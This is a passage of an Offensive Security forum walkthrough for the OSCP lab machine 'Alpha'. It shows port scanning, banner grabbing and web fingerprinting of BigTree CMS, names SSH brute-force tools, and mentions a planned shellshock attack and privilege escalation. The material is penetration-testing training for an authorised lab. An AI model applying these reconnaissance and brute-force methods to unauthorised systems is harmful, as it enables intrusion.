# OSCP Alpha

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/OSCP Alpha.pdf`
> Category: `misc`

## Page 1

Offensive Security's Complete Guide to Alpha                                                        https://forums.offensive-security.com/showthread.php?t=4689



                                                                                        Welcome, OS-28296        Notifications       My Profile   Settings   Log Out




              What's New?          Forum

            New Posts Private Messages FAQ Calendar Community      Forum Actions   Quick Links


               Forum    Pentesting With Kali   Lab Machines   Public Network   10.11.1.71    Offensive Security's Complete Guide to Alpha

                                                                                                 Results 1 to 10 of 94     Page 1 of 10 1 2 3 ...            Last
               Reply to Thread

            Thread: Offensive Security's Complete Guide to Alpha

                                                                                                                                 Thread Tools     Search Thread


                05-12-2016,   02:58 PM                                                                                                                         #1

                              g0tmi1k                                                                                                    Join Date:      Jun 2011
                              Offsec Staff
                                                                                                                                         Posts:               462




                  Offensive Security's Complete Guide to Alpha

              Welcome to Offensive Security's complete guide to "Alpha".

                                         Warning. This thread contains spoilers.
              Table of Contents:
                   Introduction
                   Abstract/Overview
                   Reconnaissance
                         DNS
                         Lab Notes/Existing Machines
                         Offsec-Ninja/IRC Bot Hint

                   Information Gathering
                         Port Scanning
                         Services (Part 1 - SSH)
                         Services (Part 2 - HTTP)
                         Web Application (Part 1 - Main)
                         Web Application (Part 2 - Hidden)
                         Vulnerabilities vs Exploits vs CVEs
                         SearchSploit (Part 1)
                         Web Application (Part 3 - [SPOILER])
                         SearchSploit (Part 2)
                         [SPOILER]
                         Web Scanners

                   Limited Shell
                         Exploit #1 - Manually (Part 1 - PoC)
                         Exploit #1 - Manually (Part 2 - Remote Shell)
                         Exploit #1 - Manually (Part 3 - Bash Trick)
                         Exploit #2 - Exploit-DB
                         Exploit #3 - Metasploit

                   Privilege Escalation
                          Information Gathering (Part 1 - OS)
                          Information Gathering (Part 2 - Running Processes)
                          Information Gathering (Part 3 - Installed Packages)
                          Information Gathering (Part 4 - Installed Programs)
                          Information Gathering (Part 5 - Config files)
                          Method #1 - [SPOILER] (Part 1 - Setup)
                          Method #1 - [SPOILER] (Part 2 - Exploiting)
                          Method #2 - [SPOILER] (Part 1 - SSH)
                          Method #2 - [SPOILER] (Part 2 - SU)

                   Post Exploitation




1 of 32                                                                                                                                                       5/10/17, 9:56 AM

## Page 2

Offensive Security's Complete Guide to Alpha                                                   https://forums.offensive-security.com/showthread.php?t=4689




              Last updated: 2016-Nov-22
              Last edited by g0tmi1k; 11-22-2016 at 03:29 PM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                                Reply       Reply With Quote



                05-12-2016,   03:09 PM                                                                                                           #2

                              g0tmi1k                                                                                       Join Date:     Jun 2011
                              Offsec Staff
                                                                                                                            Posts:             462




              Abstract/Overview
              Introduction
              This is our (Offensive Security) guide to targeting, attacking and completing the machine "Alpha".
              It is the first part of a series, with the other machines of "Beta" & "Gamma" (Coming Soon).
              During all of these machines, we will display how we go about tackling these machines, showing you all our findings & mistakes.
              Hopefully this will help build up your methodologies and techniques.

              Please note, this is a complete walk-through. We will cover everything for Alpha. As a result, if you do not want the machine to
              be spoilt for you, stop reading now.
              Note, we will not accept any other threads on the forum which contain spoilers.

              Unlike the other two machines (Beta & Gamma - Coming Soon), this is NOT an ex-OSCP exam machine - but an ex-edb
              machine (10.11.1.219), that we have brought back from the dead!

              Normally, we would recommend choosing a target based on the information you know about a machine, rather than going after
              a specific one.
              e.g. The low hanging fruit, rather than hunting for a box or working IP addresses sequentially.
              ...But we are going to break this rule for this guide.
              At this stage, using tools such as nmap/arp-scan/netdiscover would be useful to see all the machines in the subnet which we
              would have access to, then start port scanning for "key services" (DNS, FTP, HTTP/HTTPS, NetBIOS, SSH/rDesktop/VNC).

              We will cover multiple methods of gathering the necessary information to find the vulnerability, from this single issue use three
              different exploits in order to get a remote shell on the machine. To finish the guide off, two different vulnerabilities to get the
              highest level of privilege on the system, root.


              Abstract/Overview
              This machine is vulnerable to the "shellshock" exploit, via Apache's CGI module. The web application (BigTree CMS) is a decoy.
              We cover two methods to escalate privileges, either by targeting OSSEC (which is meant to protect the OS)! Or by re-trying the
              MySQL credentials to the non-root user on the box and then sudo'ing to root.

              Please note: There may be other methods of getting local access and techniques to acquire a root shell which may be
              discovered at a later date (aka undocumented solution in this guide).
              Last edited by g0tmi1k; 09-27-2016 at 09:05 AM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                                Reply       Reply With Quote



                05-12-2016,   03:19 PM                                                                                                           #3

                              g0tmi1k                                                                                       Join Date:     Jun 2011
                              Offsec Staff
                                                                                                                            Posts:             462




2 of 32                                                                                                                                         5/10/17, 9:56 AM

## Page 3

Offensive Security's Complete Guide to Alpha                                                    https://forums.offensive-security.com/showthread.php?t=4689




              Reconnaissance
              DNS
              The very first thing is to locate this machine (Alpha) in the network.
              The easier way to-do this is by completing the course material (*cough* the DNS exercise - because we did do that, right?
              *cough*).

              As this is a guide to Alpha (and not the course material), we will retract certain bits of information here.

                 Code:
                  root@kali:~# for ip in ...RETRACTED... done | column -t
                  ...SNIP...
                  71.1.11.10.in-addr.arpa   name = alpha.thinc.local.
                  ...SNIP...
                  root@kali:~#




              So we can see that 10.11.1.71 is alpha.thinc.local.




              Lab Notes/Existing Machines
              So we now have an IP address (10.11.1.71) and hostname (alpha.thinc.local).
              At this point, it would be a good time to check our lab notes (made up from information gathered from all the other machines -
              pre and post exploitation).
              e.g. Is there any mention of this machine on any network service we can reach? Or are there any personal files/filenames
              /contents that relate to Alpha?
              ...As it would be spoiling any other machine(s) - we made sure this target does not require any others to complete it.



              Offsec-Ninja/IRC Bot Hint
              Another thing we can do after we have found out the hostname for a machine, is check the #Offsec IRC bot (Offsec-Ninja).
              These clues here are not often "directly" useful. Some times its amusing quotes, other times its references to the machine which
              you may only understand AFTERWARDS. But sometimes... you may get lucky!
              For how to connect to the channel see our guide here. Make sure to register your nickname to allow you to talk in the channel.

                   < g0tmi1k_> !alpha
                   <@Offsec-Ninja> g0tmi1k_: alpha is Heroes in a half shell, turtle power.




              Note #1: This is not really useful at this stage, but it will be made clear later on...
              Note #2: Some people at this stage may already know of the reference from the franchise "Teenage Mutant Ninja Turtles".
              Last edited by g0tmi1k; 07-22-2016 at 03:29 PM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)




3 of 32                                                                                                                                   5/10/17, 9:56 AM

## Page 4

Offensive Security's Complete Guide to Alpha                                                   https://forums.offensive-security.com/showthread.php?t=4689



                                                                                                               Reply       Reply With Quote


                05-12-2016,   03:43 PM                                                                                                             #4

                              g0tmi1k                                                                                       Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                            Posts:            462




              Information Gathering
              Port Scanning
              We are going to start off by...reverting the machine!
              We haven't got a clue what state the machine is in currently and we do not want to miss anything at this stage. A student may
              of already exploited a core service, and the vulnerability kills the service, closing the port and we wouldn't be aware - we see
              this daily.

              Once the machine has successfully been reverted, we'll do a very quick port scan, then perform a complete scan afterwards.
              This allows us to start to get an idea and feel for the machine straight away without having to wait about for nmap to complete -
              else we may have to change up how we are scanning the machine.



              #1 - Light Scan
              The quick scan (not using any of nmap's inbuilt scripting engine or features) will do the "10 most common ports" (The sorting
              order of ports is based on nmap's finding over the years).

                 Code:
                  root@kali:~# nmap 10.11.1.71 --top-ports 10 --open

                  Starting Nmap 7.12 ( https://nmap.org ) at 2016-05-17 03:14 EDT
                  Nmap scan report for 10.11.1.71
                  Host is up (0.16s latency).
                  Not shown: 8 closed ports
                  PORT   STATE SERVICE
                  22/tcp open ssh
                  80/tcp open http
                  MAC Address: 00:50:56:89:54:66 (VMware)

                  Nmap done: 1 IP address (1 host up) scanned in 0.50 seconds
                  root@kali:~#




              Two ports open! They are the default ports for SSH (TCP 22), and HTTP (TCP 80).
              Note, We haven't confirmed the services behind the ports - just the default ports value are open (*cough* It would be sneaky
              thing for a system administrator/Offsec to mix up the services *cough*).
              Because port 22 is open, defaulting to the SSH service, this hints the target could be *nix based (it is possible SSH is installed
              on Windows, however it's not "common" at the time of writing - as it could change with Windows 10 in a few years' time...) -
              and add on the fact we didn't see TCP 3389 being open (Windows RDP) , *nix very often uses VNC instead - which is on a
              different port.



              #2 - Heavy Scan
              Now, we can start doing a complete scan (TCP 1 - 65,535), by using "-p-", which is a lot more network 'heavy' (so it's going to
              take longer).
              We are also going to start grabbing the service banners, based on the default service port, by doing "-sV".
              It is possible to get nmap to show its justification for its results by doing "--reason".




4 of 32                                                                                                                                        5/10/17, 9:56 AM

## Page 5

Offensive Security's Complete Guide to Alpha                                                    https://forums.offensive-security.com/showthread.php?t=4689


              ...and we haven't altered our DNS value (/etc/resolv.conf) to use the PWK lab network, so lets manually use a different value
              (removed to not spoil the course material, as it is an exercise to find it!)
              Note, we didn't use "-A" (which doesn't stand for "all") option, as it makes the output too complex for the time being (as well as
              make the scan take longer to complete).

                 Code:
                  root@kali:~# nmap 10.11.1.71 -p- -sV --reason --dns-server [RETRACTED]


                  Starting Nmap 7.12 ( https://nmap.org ) at 2016-05-17 03:30 EDT
                  Nmap scan report for alpha.thinc.local (10.11.1.71)
                  Host is up, received arp-response (0.16s latency).
                  Not shown: 65533 closed ports
                  Reason: 65533 resets
                  PORT   STATE SERVICE REASON         VERSION
                  22/tcp open ssh      syn-ack ttl 64 OpenSSH 6.6.1p1 Ubuntu 2ubuntu2 (Ubuntu Linux; protocol 2.0)
                  80/tcp open http?    syn-ack ttl 64
                  MAC Address: 00:50:56:89:54:66 (VMware)
                  Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel


                  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
                  Nmap done: 1 IP address (1 host up) scanned in 663.20 seconds
                  root@kali:~#




              As this is going to take "a while to complete" (You can see the scan took over 10 minutes to complete - the light scan, less than
              a second), we could risk starting to lightly use/poke at the target at the same time (or we can use this time to look at another
              machine, tweak/update our notes, make a drink, or get on with any other work etc.).
              We don't really want to add too much to the network traffic or the target's system load, as it may make the port scan result
              inaccurate.
              ...and if the port scan are incorrect, it's going to upset everything that follows (We have seen students spend days failing
              because of incorrect information).
              This is because port scanning is the first thing we do directly to the target - everything after all depends on its results (aka port
              scanning is THE essential core stage that we cannot afford to be incorrect - which links nicely back to reverting a
              machine before scanning!).
              So making a few requests to services would be acceptable (as a normal end user would). We don't want to start brute
              forcing services (like a hacker would), or cause any issues/errors (like a hacker may do) as that may trigger some type of
              protection and block our IP address...

              So the port scan finishes, and we only see the two ports that we already knew about. There isn't anything hiding on a sneaky
              higher port (*cough* that would be mean of us, right? *cough*). We can now start thinking about looking at the services
              behind the ports...



              #3 - Other Port Scan Types
              So far we have only touched on TCP ports. Don't forget about UDP (*cough* because we haven't *cough*).
              Nmap is able to scan for UDP services, however if you thought TCP was slow...
              There are other tools out there which are able to perform a port scan (that isn't powered by nmap). One of them being
              "unicornscan".
              I personally find this to be much quicker than nmap (in general), but it doesn't have nmap's powerful scripting engine. One of
              the advantages of it is the options, control and power you have using it, but the down side to this, unicornscan is slightly more
              "confusing" to use.
              A student of ours, superkojiman, has made a wrapper (onetwopunch - https://github.com/superkojiman/onetwopunch) which
              merges the advantages of unicornscan's speed and nmap's scripts. However, this can be something you research in your own
              time    .



              Side Note: Scanning Multiple Targets At Once & Post Exploiting




5 of 32                                                                                                                                         5/10/17, 9:56 AM

## Page 6

Offensive Security's Complete Guide to Alpha                                                   https://forums.offensive-security.com/showthread.php?t=4689


              We do not recommend scanning a "large amount" of targets at once for various reasons.
              Whilst it is "do-able", depending on your network connection (speed and how stable it is - note the VPN uses UDP and not TCP),
              you will be waiting "a while" (depending on what scanning options you use).
              When scanning over a range of targets, nmap will behave by treating all the machines equally. If a machine has a firewall
              enabled that slows nmap down (or another student attacking/reverting), nmap will then slow down all the other machines to
              match the same speed as the slowest machine, thus taking longer to complete.
              Have you ever seen: "Increasing send delay for [IP] from 0 to 5 due to max_successful_tryno increase to 4" before?
              Nmap offers a wide variety of scanning options, so it's highly recommend to check the man page to get a deeper understanding
              of the tool. A few options to look into are:

                    --max-retries
                    --max-scan-delay
                    --defeat-rst-ratelimit
                    reduce the amount of ports you're scanning at once (--top-ports 100, rather than the default 1000 or every port).
                    don't use any scripts (or really limit the amount used).
                    ...OR bash script a for loop (*cough* like in the course materials *cough*).


              Alternatively finding a machine with nmap pre-installed on it - therefore you can scan inside the network, removing a possible
              bottleneck (your ISP). There are various machines over multiple subnets with nmap on them - lazy system administrators
              forgetting to remove tools or using tools against themselves.
              ...but at this stage, you will have no idea what machines these are - but it's something to keep in mind       .
              Note, it's is NOT recommend to install nmap (or any other tools) on target machines. A reason for this is because if any other
              student reverts the machine - you would lose it. Plus, it not a "stealthy" option and in a "real life pentest" this may be out of
              scope (depends on how you're approaching the PWK labs - as there isn't a right or wrong way).
              Last edited by g0tmi1k; 07-22-2016 at 03:39 PM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                                Reply          Reply With Quote



                05-13-2016,   02:43 PM                                                                                                              #5

                              g0tmi1k                                                                                          Join Date:     Jun 2011
                              Offsec Staff
                                                                                                                               Posts:             462




              Information Gathering
              Services
              Based on the nmap report, we can only see 2x TCP ports open, 22 (Defaults to SSH) & 80 (Defaults to HTTP).
              By checking each port, we can stop ourselves from getting "tunnel vision", by spending a long time going down a rabbit
              hole only to find it's a "dead end service".


              TCP 22 (Default port for SSH)
              The SSH protocol itself is "tried and tested" services as it has been around since 1995 (SSH2 was in 2006). The most common
              service for *nix is "OpenSSH" (started in 1999). It doesn't mean it's without any (publicly known) issues. You can see for
              yourself on the CVEDetails.com page (*cough* bookmark this site *cough*)
              As a result, it's not seen as a 'low hanging fruit' attack vector, as unless something is seriously misconfigured in the SSHD
              configuration (or if there is a ssh backdoor/rootkit!) the chance of getting a shell out of the box is unlikely.
              The services often gets brute forced (*cough* it's best to have already gathered a list of usernames beforehand as well as using
              a few default usernames *cough*), however depending on how the service is configured you may need to use a "private key"
              (rather than password based) to access the box. You may or may not get a password prompt (depends on how THAT machine is
              setup), even if it only accepts keys.
              However, we may still be able to use it to get some information about the target:

                    SSH package version - Might be able to find the OS and version.
                    SSH key fingerprint - Has the key been re-used somewhere (Another machine? Same machine, just another
                    port/service?)
                    SSH banner - Any text (if at all) before the password prompt (often get legal warnings about connecting to it)




              SSH package version
              So let's use netcat to connect to the port (it will hang, so we need to kill it once we have our information):




6 of 32                                                                                                                                            5/10/17, 9:56 AM

## Page 7

Offensive Security's Complete Guide to Alpha                                                https://forums.offensive-security.com/showthread.php?t=4689


                 Code:
                  root@kali:~# nc -nv 10.11.1.71 22
                  (UNKNOWN) [10.11.1.71] 22 (ssh) open
                  SSH-2.0-OpenSSH_6.6.1p1 Ubuntu-2ubuntu2
                  ^C
                  root@kali:~#




              So we can see the target OS is "Ubuntu", using "OpenSSH v6.6" (and package is 2ubuntu2). Using this, we can look it up on
              Ubuntu's website. So using this information, there is a good chance the target is Ubuntu 14.04 LTS.




              SSH key fingerprint
              So when you connect to a SSH service for the first time, SSH will prompt you "do you trust this key"?:

                 Code:
                  root@kali:~# ssh root@10.11.1.71
                  The authenticity of host '10.11.1.71 (10.11.1.71)' can't be established.
                  ECDSA key fingerprint is SHA256:AibCWx1KvdJmNHd3KVsYksWtveJPdLZAsHMIChsTeHE.
                  Are you sure you want to continue connecting (yes/no)?




              Now what happens if you see multiple SSH services on different ports which have the same key? What could it mean if they are
              different? Why would you see the same key on another box? All questions to think about... As this is not the case here, we will
              not answer that     (*cough* but it is in the labs *cough*).
              On this subject: A useful resource ~ https://github.com/rapid7/ssh-badkeys




7 of 32                                                                                                                                   5/10/17, 9:56 AM

## Page 8

Offensive Security's Complete Guide to Alpha                                               https://forums.offensive-security.com/showthread.php?t=4689


              SSH banner
              Let's go ahead and continue off from the previous command and accept the key:

                Code:
                 Are you sure you want to continue connecting (yes/no)? yes
                 Warning: Permanently added '10.11.1.71' (ECDSA) to the list of known hosts.
                 root@10.11.1.71's password:^C

                 root@kali:~#




              So there wasn't any text above the password prompt.
              But we DO get a password prompt, so the machine may accept SOME users with a password, rather than keys (or both!).

              Example of a banner (able to get some information from it too - domain name!).



              Nmap Scripts
              We can use nmap to help us out. First, let's check what scripts we have (based on our nmap version):
                Code:
                 root@kali:~# ls -lh /usr/share/nmap/scripts/*ssh*
                 -rw-r--r-- 1 root root 5.6K Mar 31 08:51 /usr/share/nmap/scripts/ssh2-enum-algos.nse
                 -rw-r--r-- 1 root root 16K Mar 31 08:51 /usr/share/nmap/scripts/ssh-hostkey.nse
                 -rw-r--r-- 1 root root 1.5K Mar 31 08:51 /usr/share/nmap/scripts/sshv1.nse
                 root@kali:~#




              So by using "-sV" and "--script=ssh-hostkey", we can automate the banner grabbing as well as key fingerprints.

                Code:
                 root@kali:~# nmap 10.11.1.71 -p 22 -sV --script=ssh-hostkey
                 ...SNIP...
                 PORT   STATE SERVICE VERSION
                 22/tcp open ssh      OpenSSH 6.6.1p1 Ubuntu 2ubuntu2 (Ubuntu Linux; protocol 2.0)
                 | ssh-hostkey:
                 |_ 1024 72:b5:55:80:1b:24:d6:f3:bf:a5:c5:98:1b:01:03:90 (DSA)
                 ...SNIP...
                 root@kali:~#




              Summary
              Recommend SSH brute force tools: A custom wordlist for the target (using another vulnerability or CeWL/wordhound),
              Hydra (don't forget about "-e [VALUES]"), Patator (Password fuzzer rather than brute force), Crowbar (great for brute forcing




8 of 32                                                                                                                                 5/10/17, 9:56 AM

## Page 9

Offensive Security's Complete Guide to Alpha                                                  https://forums.offensive-security.com/showthread.php?t=4689


              private keys), Metasploit's ssh_login.



              Trouble Shooting: Midway Scanning, port closed?
              During our poking about, we noticed after running a few commands, the service started to have a delay in response time. Then
              SSH completely stopped responding.
              Scanning it again with nmap, we see the port has changed status (its now filtered):

                 Code:
                  root@kali:~# nmap -p 22 -sV 10.11.1.71
                  ...SNIP...
                  22/tcp filtered ssh
                  ...SNIP...
                  Nmap done: 1 IP address (1 host up) scanned in 2.51 seconds
                  root@kali:~#




              Oh dear! There's a chance another student has altered the box (though slim, as the machine is still up and responding),
              however what is much more likely is we have triggered some type of "defense" on the machine. There's various solutions in
              order to stop brute force attempts (multiple failed logins over a period of time), e.g. a common one is "fail2ban". We may of just
              locked ourselves out (could be just THAT port or the complete machine).
              Either we can wait until this times out (we don't know how long that would be), or revert the machine.
              Note: There are various machines with this in place throughout our PWK/OSCP labs. You would not have to wait more than 15
              minutes before you would become unbanned.
              Last edited by g0tmi1k; 07-21-2016 at 10:09 AM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                              Reply      Reply With Quote



                05-16-2016,   10:52 AM                                                                                                        #6

                              g0tmi1k                                                                                     Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                          Posts:            462




              Information Gathering
              Services
              TCP 80 (Default port for HTTP)
              Note: Warning HUGE CONTENT! This could be a whole course in just this subject. There is no way we can cover *everything* in
              this post!

              Before we start:

                    Web servers (e.g. Apache/Nginx/IIS) are not the same as web applications (e.g. Wordpress/Jooma).
                         Web applications may talk to other services on the OS (such as a database - MySQL/MSSQL)
                         E.g. End User <-> Web Server <-> Web Application <--> Database
                         And the terms: The Internet (e.g. infrastructure) is not the same as WWW (World Wide Web - web
                         applications)




9 of 32                                                                                                                                      5/10/17, 9:56 AM

## Page 10

Offensive Security's Complete Guide to Alpha                                                https://forums.offensive-security.com/showthread.php?t=4689


                    Web servers (e.g. Apache/Nginx/IIS) are not the same as web services (e.g. html/json/xml).
                    Web servers (e.g. Apache/Nginx/IIS) may have multiple technologies powering them (e.g. PHP/ASP) via handlers.
                         These server side technologies are executed on the target directly, not the end users browser (like
                         Javascript).
                         These server side technologies often have more issues with them, as they have a lot more different
                         moving parts, as they need to render/process/execute code written by end users (and the end users
                         code is a whole other set of issues).

                    Web servers run on the port (e.g. TCP 80). There can only be a single web server.
                         However, there may be multiple web applications running on the web server.
                         Some may be "hidden". E.g. not linked/clickable from the landing page. Therefore you need to know the
                         URL to go to.
                         e.g. A common hidden web application is PHPMyAdmin.

                    Web servers may have multiple "modules" (e.g. Apache) loaded, that expand their functionally (and also be
                    misconfigured!)
                         E.g. /service-status or "index of /" as well as SSL/TLS.


              Web servers are found *everywhere* now (examples: traditionally GUI desktop applications moving to a web UI, CLI tool
              developers using a web UI, or mobile applications just being a browser pointing to selected web page, and embedded device
              hardware to control network hardware).

              Web servers themselves are "dumb", as they only serve/display out what is sent to them. They do not do any processing or
              rending themselves.

              The common services you will see is Apache (both on Windows & *nix), Ngnix (Easier on *nix, but there is a Windows port),
              and Internet Information Services (IIS - Windows only... for the time being!).
              Each of them have had (publicly known) issues over the years (Apache, Ngnix, IIS) and they have also had their share of "big"
              vulnerabilities (which have public exploits - Apache, Nginx, IIS). However, these three services are much more "stable" because
              they have been around for so long (older the version, the more issues - *cough* so it's always worth a checking to see if there
              is something *cough*). However, there are other web servers other than these three, which haven't been beaten up over the
              years (*cough* and you may find a few in the labs *cough*).
              On the subject of Apache on Windows, it is common to see Apache installed/used as a "package"/bundle, such as XAMPP and
              WAMP. This then includes other "useful" services at the same time.
              So these services directly may not give you a nice shell straight away, what's behind them MIGHT (server side technologies,
              Web Application, Database). What they are great with is getting information about the target from. Most web servers are
              "public", allowing anyone to access them.
              However, it is worth noticing the different in basic/digest/HTTP authentication (aka when you get a popup when trying to access
              a URL) which happens on the web server, whereas there may be authentication in the web application (e.g. http forms). Some
              times the authentication is done incorrectly, and only the 'default/landing' page has a password prompt, but if you
              knew/guessed a URL - you may still be able to access it...

              Because of the range/scale of what the service allows access to, it's often one of the first services we start probing
              at. Depending on the web application(s) we can access it may be the low hanging fruit. Until we access the service,
              we don't know what's behind it.

              However, before jumping into the web application, let's check the headers from the web server and default landing page:

                 Code:
                  root@kali:~# curl -i 10.11.1.71
                  HTTP/1.1 302 Found
                  Date: Mon, 16 May 2016 22:39:48 GMT
                  Server: Apache/2.4.7 (Ubuntu)
                  X-Powered-By: PHP/5.5.9-1ubuntu4.4
                  Location: site/index.php/
                  Content-Length: 0
                  Content-Type: text/html


                  root@kali:~#




              So straight away:
                    Our request is being redirected (HTTP 302) to: "site/index.php/" (Notice how it is two subfolders deep. What is in




10 of 32                                                                                                                                  5/10/17, 9:56 AM

## Page 11

Offensive Security's Complete Guide to Alpha                                                 https://forums.offensive-security.com/showthread.php?t=4689


                    just /site/?)
                    The web server appears to be "Apache 2.4.7" on Ubuntu (which matches what we know from SSH)
                    Good chance of there being PHP on the server: "v5.5.9 " as well as in the URL redirect: "site/index.php/"




              Summary
              So what we know this far:
                   IP: 10.11.1.71 (DNS: alpha.thinc.local)
                   Ports: TCP 22, TCP 80 (Might have UDP)
                   OS: Ubuntu (Possibly 14.04 - Trusty Tahr)
                   Services & Applications:
                         OpenSSH 6.6 - Requires authentication. Might need to brute force it.
                         Apache 2.4.7 & PHP 5.5.9 - No credentials required to access it. Best bet for the entry point (unless
                         there's another machine dependence).

                    Options left (in order of priority)
                          Explore the web application.
                          Search for vulnerabilities in the known services & applications.
                          Brute force SSH with common & weak credentials.
              Last edited by g0tmi1k; 11-22-2016 at 03:41 PM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                           Reply       Reply With Quote



                05-16-2016,   01:47 PM                                                                                                      #7

                              g0tmi1k                                                                                   Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                        Posts:            462




              Information Gathering
              Web Application (Main)
              Web Application (HTML)
              Time to put our "end user" hat on again. What we mean by this is "use the application, don't try and break it".
              What information can you gather by just clicking about and reading what's on screen.

              First thing, let's follow the redirect.
                 Code:
                  root@kali:~# curl -i -L 10.11.1.71
                  HTTP/1.1 302 Found
                  ...SNIP...
                  HTTP/1.1 200 OK
                  ...SNIP...
                  Set-Cookie: PHPSESSID=f81qqe1crdio83ikmumnpanbe3; path=/
                  ...SNIP...
                  Content-Length: 6845
                  Content-Type: text/html


                  < !DOCTYPE html>
                  < html lang="en">
                      < head>
                          < meta http-equiv="Content-type" content="text/html; charset=utf-8" />
                          < meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
                          < meta name="keywords" content="" />
                          < meta name="description" content="" />

                            < title>Trees of Large Sizes< /title>
                          < link rel="stylesheet" href="http://10.11.1.71/site/index.php/css/site.css" type="text/css" media="all" />
                          < link rel="stylesheet" href="http://10.11.1.71/site/css/print.css" type="text/css" media="print" />
                  ...SNIP...
                  root@kali:~#




11 of 32                                                                                                                                   5/10/17, 9:56 AM

## Page 12

Offensive Security's Complete Guide to Alpha                                                https://forums.offensive-security.com/showthread.php?t=4689




              It's a valid web application (rather than a default welcome message). So we can see the raw HTML code, which makes up the
              web page (because this isn't processed on the remote server - unlike PHP code).



              Web Application (GUI)
              Let's now start up a GUI web browser to see what the page looks like (as a end user).




12 of 32                                                                                                                                  5/10/17, 9:56 AM

## Page 13

Offensive Security's Complete Guide to Alpha   https://forums.offensive-security.com/showthread.php?t=4689




13 of 32                                                                                5/10/17, 9:56 AM

## Page 14

Offensive Security's Complete Guide to Alpha                                                  https://forums.offensive-security.com/showthread.php?t=4689




              A few things we like to check are : comments (as these wouldn't be seen when rendered), the web application name / version,
              and links to other pages/domains.



              Web Application (Internal & External Links)
              We can't see any HTML comments in the code, so lets now quickly check the title tag (as that can have the web application
              name in it) as well as any links:
                 Code:
                  root@kali:~# curl 10.11.1.71 -s -L | grep "title\|href" | sed -e 's/^[[:space:]]*//'
                  < title>Trees of Large Sizes< /title>
                  < link rel="stylesheet" href="http://10.11.1.71/site/index.php/css/site.css" type="text/css" media="all" />
                  ...SNIP...
                  < a href="http://10.11.1.71/site/index.php/" class="branding">Trees of Large Sizes< /a>
                  ...SNIP...
                  < a href="http://en.wikipedia.org/wiki/Sequoia_%28genus%29" class="more" target="_blank">Read More< /a>
                  ...SNIP...
                  < a href="http://commons.wikimedia.org/wiki/File%3ASequoia_sempervirens_BigSur.jpg" target="_blank" class="credit active">
                  ...SNIP...
                  < p>Later in life, Tureaud angered the residents of a Chicago suburb called Lake Forest, by cutting down more than a hundred oak
                  < p>< strong>BigTree CMS< /strong>< br /> < span>2026 East Lombard Street < br />Baltimore, MD 21231 < /span>< br />< a href="ma
                  < a href="http://www.facebook.com/BigTreeCms" class="facebook" target="_blank">Facebook< small>Like us on Facebook< /small>< /a>
                  < a href="http://www.twitter.com/bigtreecms" class="twitter" target="_blank">Twitter< small>Follow us on Twitter< /small>< /a>
                  root@kali:~#




              Web Application (HTML Render)
              So thats all great, but let's now see what the web page renders like.
              At this point we can start up iceweasel/firefox/chrome to look at the page... instead, let's stick with command line for the time
              being. Welcome "html2text".

                 Code:
                  root@kali:~# curl 10.11.1.71 -s -L | html2text -width '99' | uniq
                  ...SNIP...
                  *** Mr. T Can Chop Down 20 Trees Per Hour ***
                  In July 1976, Tureaud's platoon sergeant punished him by giving him the detail of chopping down
                  trees during training camp at Fort McCoy in Wisconsin, but did not tell him how many trees, so
                  Tureaud single-handedly chopped down over seventy trees from 6:30 am to 10:00 am, until a shocked
                  ...SNIP...
                  * Contact *
                  BigTree CMS
                  ...SNIP...
                  support@bigtreecms.org
                  * Accounts *
                  FacebookLike_us_on_Facebook TwitterFollow_us_on_Twitter
                  * About the BigTree Sample Site *
                  This site is distributed as a technical demonstration of the open source software product BigTree
                  CMS.
                  ...SNIP...
                  root@kali:~#




14 of 32                                                                                                                                     5/10/17, 9:56 AM

## Page 15

Offensive Security's Complete Guide to Alpha                                                      https://forums.offensive-security.com/showthread.php?t=4689




              At the top of the page, you would see a lot of content (however it has been snipped out), which is all the navigation menus,
              then it moves onto content. It doesn't "fully" make sense or fit in. Then theres some non English text (removed). Lastly, there's
              some text at the bottom (in the footer), which is exactly what we are looking for: "About the BigTree Sample Site ...SNIP...
              demonstration of the open source software product BigTree CMS".
              So its a sample site (which explains the odd context of content now), using BigTree CMS.



              Web Application (Social Networks)
              This can also be re-enforced by one of the social network links, twitter (http://www.twitter.com/bigtreecms):

                  BigTree CMS is an open source content management system built on PHP and MySQL. It was created by, and for, user experience and
                  content strategy experts




15 of 32                                                                                                                                            5/10/17, 9:56 AM

## Page 16

Offensive Security's Complete Guide to Alpha                                               https://forums.offensive-security.com/showthread.php?t=4689




              Web Application (Accessing The Source Code)
              So following the social network home page link (https://www.bigtreecms.org/), we can click about until we get the source code
              (https://github.com/bigtreecms/BigTree-CMS/).
              One of the key files we see is called "/README.md".




16 of 32                                                                                                                                 5/10/17, 9:56 AM

## Page 17

Offensive Security's Complete Guide to Alpha                                                   https://forums.offensive-security.com/showthread.php?t=4689




              This is important to us as it contains the "Changelog". Using this, we are able to find out the version of the software.



17 of 32                                                                                                                                 5/10/17, 9:56 AM

## Page 18

Offensive Security's Complete Guide to Alpha                                                  https://forums.offensive-security.com/showthread.php?t=4689



                 Code:
                  root@kali:~# curl 10.11.1.71/README.md
                  BigTree CMS 4.0
                  ===============
                  < http://www.bigtreecms.org/>
                  ...SNIP...
                  Changelog
                  ---------

                  ### 4.0.6 Release
                  ...SNIP...
                  root@kali:~#




              Bingo! So now we know the name and version, BigTree CMS v4.0.6.



              Summary
              We now have a few options we could do:
                   Poke about a bit more, trying to read any (custom?) content - however, as this is a sample site, maybe not a good
                   idea
                   Try and find the admin control panel - however, we don't have a list of user names to try yet. Could try some we
                   have already gotten in the lab or lookup the default value.
                   Try and find any other web applications on the site (e.g. checking /robots.txt or brute forcing URLs) - This will take
